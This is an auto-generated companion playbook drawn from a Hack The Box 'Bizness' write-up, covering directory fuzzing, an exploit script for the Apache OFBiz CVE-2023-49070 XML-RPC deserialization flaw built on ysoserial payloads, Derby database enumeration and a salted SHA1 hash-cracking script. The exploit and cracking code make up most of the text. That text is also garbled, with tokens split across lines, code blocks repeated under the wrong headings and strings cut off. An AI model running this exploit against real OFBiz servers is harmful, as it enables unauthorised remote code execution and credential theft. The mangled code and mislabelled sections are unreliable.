# 1/16

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FE255606A09E6C96`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/unclasified/Bizness/tobor88_Bizness.pdf
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/unclasified/Bizness/tobor88_Bizness.pdf
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** 

## Description

In my nmap results I am able to see there is a redirect from 10,129.13.17 to bizness.htb

## Concept

: https://nvd.nist.gov/vuln/detail/CVE-2023-49070 The PoC README veri ﬁ es the version is susceptible to the PoC 8/16

## Objective

Reproduce the documented solution for 1/16 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Screenshot Evidence
- Contents of ex.py
- Contents of ex.py (command 2)
- Contents of ex.py (command 3)

## Tools

nmap, ffuf, curl, wget, python, strings, file, hashcat, john, git

## Phases

### analysis: Screenshot Evidence

5/16 All HTML methods to this page redirect me to the home page so I started a URL discovery looking for PHP extensions The fuzz discovered a login page for multiple areas

**Expected:** # Command Executed
ffuf -w
/
usr
/
share
/
dirbuster
/
wordlists
/
directory-list-2.3-medium.txt -u https
://
bizness.htb
/
FUZZ -H
'User-
Agent: User-Agent Mozilla/5.0 (X11; Linux x86_64; rv:109.0
) Gecko/20100101 Firefox/115.0'
-c --fw 1 -e .php -recursion

### analysis: Contents of ex.py

9/16 10/16 I executed the exploit and I was then able to read the user ﬂ ag

```python
import
requests, sys, subprocess,base64,urllib3,os
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
```

**Expected:** headers = {
'Content-Type'
:
'application/xml'
}
...
try
:
payload=subprocess.check_output([
"java"
,
"-jar"
,
"ysoserial-all.jar"
,
"CommonsBeanutils1"
,arg])
except
:
sys.exit(
"""
Command didn't executed, please make sure you have java binary v11
this exploit tested on this env
openjdk version "11.0.17" 2022-10-18
OpenJDK Runtime Environment (build 11.0.17+8-post-Debian-2)
OpenJDK 64-Bit Server VM (build 11.0.17+8-post-Debian-2, mixed mode, sharing)
"""
)
...
base64_payload=base64.b64encode(payload).decode()
xml_data =
'''

RCE-Test

rce

%s

'''
%base64_payload
r=requests.post(url+
"webtools/control/xmlrpc;/?
USERNAME=Y&PASSWORD=<REDACTED_SECRET>"
,data=xml_data,headers=headers,verify=
False
)
if
"java.lang.reflect.InvocationTargetException"
in
r.text:
print
(
"Exploit Completed Successfully !"
)
else
:
print
(
"Not Sure Worked or not "
)
...
if
"No such service"
in
r.text:
print
(
"Exploit Compl

### analysis: Contents of ex.py (command 2)

9/16 10/16 I executed the exploit and I was then able to read the user ﬂ ag

```python
def
rce
(url,arg):
```

**Expected:** headers = {
'Content-Type'
:
'application/xml'
}
...
try
:
payload=subprocess.check_output([
"java"
,
"-jar"
,
"ysoserial-all.jar"
,
"CommonsBeanutils1"
,arg])
except
:
sys.exit(
"""
Command didn't executed, please make sure you have java binary v11
this exploit tested on this env
openjdk version "11.0.17" 2022-10-18
OpenJDK Runtime Environment (build 11.0.17+8-post-Debian-2)
OpenJDK 64-Bit Server VM (build 11.0.17+8-post-Debian-2, mixed mode, sharing)
"""
)
...
base64_payload=base64.b64encode(payload).decode()
xml_data =
'''

RCE-Test

rce

%s

'''
%base64_payload
r=requests.post(url+
"webtools/control/xmlrpc;/?
USERNAME=Y&PASSWORD=<REDACTED_SECRET>"
,data=xml_data,headers=headers,verify=
False
)
if
"java.lang.reflect.InvocationTargetException"
in
r.text:
print
(
"Exploit Completed Successfully !"
)
else
:
print
(
"Not Sure Worked or not "
)
...
if
"No such service"
in
r.text:
print
(
"Exploit Compl

### analysis: Contents of ex.py (command 3)

9/16 10/16 I executed the exploit and I was then able to read the user ﬂ ag

```python
def
dns
(url,arg):
try
:
payload=subprocess.check_output([
"java"
,
"-jar"
,
"ysoserial-all.jar"
,
"URLDNS"
,arg])
except
:
sys.exit(
"""
Command didn't executed, please make sure you have java binary v11
this exploit tested on this env
openjdk version "11.0.17" 2022-10-18
OpenJDK Runtime Environment (build 11.0.17+8-post-Debian-2)
OpenJDK 64-Bit Server VM (build 11.0.17+8-post-Debian-2, mixed mode, sharing)
"""
)
base64_payload=base64.b64encode(payload).decode()
xml_data =
'''

Dns

rce

%s

'''
%base64_payload
r=requests.post(url+
"webtools/control/xmlrpc;/?
USERNAME=Y&PASSWORD=<REDACTED_SECRET>"
,data=xml_data,headers=headers,verify=
False
)
```

**Expected:** headers = {
'Content-Type'
:
'application/xml'
}
...
try
:
payload=subprocess.check_output([
"java"
,
"-jar"
,
"ysoserial-all.jar"
,
"CommonsBeanutils1"
,arg])
except
:
sys.exit(
"""
Command didn't executed, please make sure you have java binary v11
this exploit tested on this env
openjdk version "11.0.17" 2022-10-18
OpenJDK Runtime Environment (build 11.0.17+8-post-Debian-2)
OpenJDK 64-Bit Server VM (build 11.0.17+8-post-Debian-2, mixed mode, sharing)
"""
)
...
base64_payload=base64.b64encode(payload).decode()
xml_data =
'''

RCE-Test

rce

%s

'''
%base64_payload
r=requests.post(url+
"webtools/control/xmlrpc;/?
USERNAME=Y&PASSWORD=<REDACTED_SECRET>"
,data=xml_data,headers=headers,verify=
False
)
if
"java.lang.reflect.InvocationTargetException"
in
r.text:
print
(
"Exploit Completed Successfully !"
)
else
:
print
(
"Not Sure Worked or not "
)
...
if
"No such service"
in
r.text:
print
(
"Exploit Compl

### privilege_escalation: PrivEsc

In my enumeration I discovered and interesting application called Derby which can be used by Apache as a Java database (RDBMS). This must be where database information is stored as there are no SQL servers on the server

**Expected:** # Command Executed
ls
-la
/
opt
/
ofbiz
/
runtime
/
data
/
derby

### analysis: ofbiztenant/seg0/

There are a ton of dat ﬁ les 13/16

**Expected:** # Command Executed
find
/
opt
/
ofbiz -type f -name
'*.dat'
2>
/
dev
/
null

### analysis: Contents of Python Script

I was then able to crack the hash

```python
#!/usr/bin/env python3
import
hashlib
import
base64
import
os
from
tqdm
import
tqdm
```

**Expected:** self
.hash_type = hash_type
self
.pbkdf2_iterations = pbkdf2_iterations
...
if
not
salt:
salt = base64.urlsafe_b64encode(os.urandom(
16
)).decode(
'utf-8'
)
hash_obj = hashlib.new(
self
.hash_type)
hash_obj.update(salt.encode(
'utf-8'
))
hash_obj.update(value)
hashed_bytes = hash_obj.digest()
result = f
"${self.hash_type}${salt}$
{base64.urlsafe_b64encode(hashed_bytes).decode('utf-8').replace('+', '.')}"
return
result
...
try
:
hash_obj = hashlib.new(
self
.hash_type)
hash_obj.update(salt.encode(
'utf-8'
))
hash_obj.update(value)
hashed_bytes = hash_obj.digest()
return
base64.urlsafe_b64encode(hashed_bytes).decode(
'utf-8'
).replace(
'+'
,
'.'
)
except
hashlib.NoSuchAlgorithmException
as
e:
raise
Exception
(f
"Error while computing hash of type {self.hash_type}: {e}"
)
...
hash_type =
"SHA1"
salt =
"d"
search =
"$SHA1$d$uP0_QaVBpDWFeo8-dRzDqRwXQ2I="
wordlist =
'/usr/share/wordlists/rockyou.txt'
encryptor = PasswordEncryptor(hash_type)
total_lines =
sum
(
1
for
_
in
open
(wordlist,
'r'
, encoding=
'latin-1'
))
...
with
open
(wordlist,
'r'
, encoding=
'latin-1'
)
as
password_list:
for
password
in
tqdm(password_list, total=total_lines, desc=
"Processing"
):
value = password.strip()
..

### analysis: Contents of Python Script (command 2)

I was then able to crack the hash

```python
class
PasswordEncryptor
:
def
__init__
(
self
, hash_type=
"SHA"
, pbkdf2_iterations=
10000
):
```

**Expected:** self
.hash_type = hash_type
self
.pbkdf2_iterations = pbkdf2_iterations
...
if
not
salt:
salt = base64.urlsafe_b64encode(os.urandom(
16
)).decode(
'utf-8'
)
hash_obj = hashlib.new(
self
.hash_type)
hash_obj.update(salt.encode(
'utf-8'
))
hash_obj.update(value)
hashed_bytes = hash_obj.digest()
result = f
"${self.hash_type}${salt}$
{base64.urlsafe_b64encode(hashed_bytes).decode('utf-8').replace('+', '.')}"
return
result
...
try
:
hash_obj = hashlib.new(
self
.hash_type)
hash_obj.update(salt.encode(
'utf-8'
))
hash_obj.update(value)
hashed_bytes = hash_obj.digest()
return
base64.urlsafe_b64encode(hashed_bytes).decode(
'utf-8'
).replace(
'+'
,
'.'
)
except
hashlib.NoSuchAlgorithmException
as
e:
raise
Exception
(f
"Error while computing hash of type {self.hash_type}: {e}"
)
...
hash_type =
"SHA1"
salt =
"d"
search =
"$SHA1$d$uP0_QaVBpDWFeo8-dRzDqRwXQ2I="
wordlist =
'/usr/share/wordlists/rockyou.txt'
encryptor = PasswordEncryptor(hash_type)
total_lines =
sum
(
1
for
_
in
open
(wordlist,
'r'
, encoding=
'latin-1'
))
...
with
open
(wordlist,
'r'
, encoding=
'latin-1'
)
as
password_list:
for
password
in
tqdm(password_list, total=total_lines, desc=
"Processing"
):
value = password.strip()
..

### analysis: Contents of Python Script (command 3)

I was then able to crack the hash

```python
def
cbytes
(
self
, salt, value):
```

**Expected:** self
.hash_type = hash_type
self
.pbkdf2_iterations = pbkdf2_iterations
...
if
not
salt:
salt = base64.urlsafe_b64encode(os.urandom(
16
)).decode(
'utf-8'
)
hash_obj = hashlib.new(
self
.hash_type)
hash_obj.update(salt.encode(
'utf-8'
))
hash_obj.update(value)
hashed_bytes = hash_obj.digest()
result = f
"${self.hash_type}${salt}$
{base64.urlsafe_b64encode(hashed_bytes).decode('utf-8').replace('+', '.')}"
return
result
...
try
:
hash_obj = hashlib.new(
self
.hash_type)
hash_obj.update(salt.encode(
'utf-8'
))
hash_obj.update(value)
hashed_bytes = hash_obj.digest()
return
base64.urlsafe_b64encode(hashed_bytes).decode(
'utf-8'
).replace(
'+'
,
'.'
)
except
hashlib.NoSuchAlgorithmException
as
e:
raise
Exception
(f
"Error while computing hash of type {self.hash_type}: {e}"
)
...
hash_type =
"SHA1"
salt =
"d"
search =
"$SHA1$d$uP0_QaVBpDWFeo8-dRzDqRwXQ2I="
wordlist =
'/usr/share/wordlists/rockyou.txt'
encryptor = PasswordEncryptor(hash_type)
total_lines =
sum
(
1
for
_
in
open
(wordlist,
'r'
, encoding=
'latin-1'
))
...
with
open
(wordlist,
'r'
, encoding=
'latin-1'
)
as
password_list:
for
password
in
tqdm(password_list, total=total_lines, desc=
"Processing"
):
value = password.strip()
..

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/unclasified/Bizness/tobor88_Bizness.pdf`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/unclasified/Bizness/tobor88_Bizness.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
